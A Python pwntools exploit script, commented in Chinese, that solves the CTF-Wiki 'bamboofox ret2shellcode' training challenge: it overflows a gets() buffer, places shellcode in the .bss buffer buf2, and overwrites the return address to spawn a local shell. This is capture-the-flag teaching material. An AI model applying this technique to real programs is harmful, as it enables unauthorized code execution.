#!/usr/bin/env python3
"""
ret2shellcode —— 把 shellcode 写进 .bss 的 buf2，再跳转执行

程序：bamboofox ret2shellcode（CTF-Wiki，i386）
保护：Partial RELRO / No canary / NX disabled（GNU_STACK=RWE）/ No PIE / 有 RWX 段
漏洞：gets(buf) 栈溢出；随后 strncpy(buf2, buf, 100) 把输入复制到 .bss

利用：
  main 的栈帧里 buf 与 buf2 指向同一段输入，gets 先把 shellcode 读进栈，
  strncpy 再把它复制到 .bss 的 buf2（0x0804a080）。返回地址覆盖为 buf2，
  程序返回后直接在 buf2 上执行 shellcode。
"""

from common import *

OFFSET = 112


def main():
    parser = build_parser("ret2shellcode exploit")
    parser.add_argument(
        "--compat",
        action="store_true",
        help="用 setarch -X 打开 READ_IMPLIES_EXEC（等价于老内核上 NX 关闭的语义）",
    )
    args = parser.parse_args()
    init()

    elf = ELF(bin_path("ret2shellcode"))
    buf2 = elf.symbols["buf2"]
    log.info("buf2 = %#x", buf2)
    check(buf2 == 0x0804A080, "buf2 地址与题目一致")

    shellcode = asm(shellcraft.sh())
    log.info("shellcraft.sh() 长度 = %d 字节", len(shellcode))
    check(len(shellcode) <= OFFSET, "shellcode 长度小于返回地址偏移")
    check(b"\n" not in shellcode, "shellcode 中不含换行符（gets 会截断）")

    # 用 NOP 填充到返回地址，返回地址写 buf2
    payload = shellcode.ljust(OFFSET, b"\x90") + p32(buf2)
    log.info("payload = shellcode + NOP 填充 + p32(buf2)，共 %d 字节", len(payload))

    p = process(
        ["setarch", "-X", bin_path("ret2shellcode")]
        if args.compat
        else bin_path("ret2shellcode")
    )
    p.recvuntil(b"!!!")
    p.sendline(payload)
    return finish(p, args)


if __name__ == "__main__":
    raise SystemExit(0 if main() else 1)
